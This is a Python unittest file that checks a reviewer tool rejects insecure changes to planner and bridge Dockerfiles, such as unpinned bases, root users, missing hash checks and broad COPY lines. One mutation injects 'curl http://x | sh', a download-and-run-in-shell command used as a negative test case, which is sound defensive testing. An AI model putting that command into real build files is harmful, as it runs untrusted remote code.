"""Static Dockerfile contract tests for planner and bridge images; offline."""
import unittest
from pathlib import Path

from tools.check_planner_bridge_dockerfiles import BASE, ROOT, SPECS, DockerfileError, review

PLANNER = "deploy/update-planner/Dockerfile"
BRIDGE = "deploy/release-bridge/Dockerfile"


def text(path):
    return (ROOT / path).read_text(encoding="utf-8")


class DockerfileContractTests(unittest.TestCase):
    def test_real_files_pass(self):
        for path in SPECS:
            review(path, text(path))

    def mutate(self, path, old, new):
        source = text(path)
        self.assertIn(old, source)
        with self.assertRaises(DockerfileError):
            review(path, source.replace(old, new, 1))

    def test_mutations_rejected(self):
        for path in SPECS:
            self.mutate(path, "ARG VERIFIED_PYTHON_BASE\nFROM ${VERIFIED_PYTHON_BASE}",
                        "FROM python:3.12")
            self.mutate(path, "USER 10001:10001", "USER 0:0")
            self.mutate(path, "--require-hashes \\\n      --dest", "--dest")
            self.mutate(path, "--only-binary=:all: --require-hashes -r", "--require-hashes -r")
            self.mutate(path, "RUN python", "RUN curl http://x | sh; python")
            self.mutate(path, "WORKDIR", "EXPOSE 1\nWORKDIR")
            self.mutate(path, "CMD [", "CMD [\"sh\", ")

    def test_locks_are_not_mixed(self):
        self.mutate(PLANNER, "deploy/unraid-mcp/requirements.docker-only.lock /tmp",
                    "requirements-bridge.lock /tmp")
        self.mutate(BRIDGE, "COPY requirements-bridge.lock /tmp",
                    "COPY deploy/unraid-mcp/requirements.docker-only.lock /tmp")

    def test_copy_lists_are_exact(self):
        self.mutate(PLANNER, "COPY tools/update_planner", "COPY tools")
        self.mutate(BRIDGE, "COPY bridge /opt", "COPY . /opt")

    def test_bridge_has_writable_home_for_sigstore(self):
        self.mutate(BRIDGE, "HOME=/tmp/home", "HOME=/root")

    def test_planner_has_no_bridge_or_sigstore_code(self):
        self.assertNotIn("COPY bridge", text(PLANNER))
        self.assertNotIn("sigstore", text(PLANNER).lower())

    def test_base_pin_matches_existing_reviewed_image(self):
        existing = (ROOT / "tools/check_readonly_oci.py").read_text(encoding="utf-8")
        self.assertIn(BASE, existing)

    def test_every_copied_source_exists(self):
        for path, spec in SPECS.items():
            for group in spec["copies"]:
                for item in group.split():
                    self.assertTrue((ROOT / item).exists(), item)

    def test_import_closure_is_copied(self):
        import re
        def imports(root_dir):
            found = set()
            for f in Path(ROOT / root_dir).rglob("*.py"):
                found |= set(re.findall(r"^\s*(?:from|import) (tools\.[a-z_]+)", f.read_text(), re.M))
            return found
        allowed_planner = {"tools.update_planner", "tools.private_update_preflight", "tools.private_release_candidate"}
        self.assertLessEqual(imports("tools/update_planner"), allowed_planner)
        self.assertLessEqual(imports("bridge"), {"tools.private_release_candidate"})
        # The forwarder shares the bridge image and must stay standard-library only.
        self.assertEqual(imports("tools/bridge_forwarder"), set())


if __name__ == "__main__":
    unittest.main()
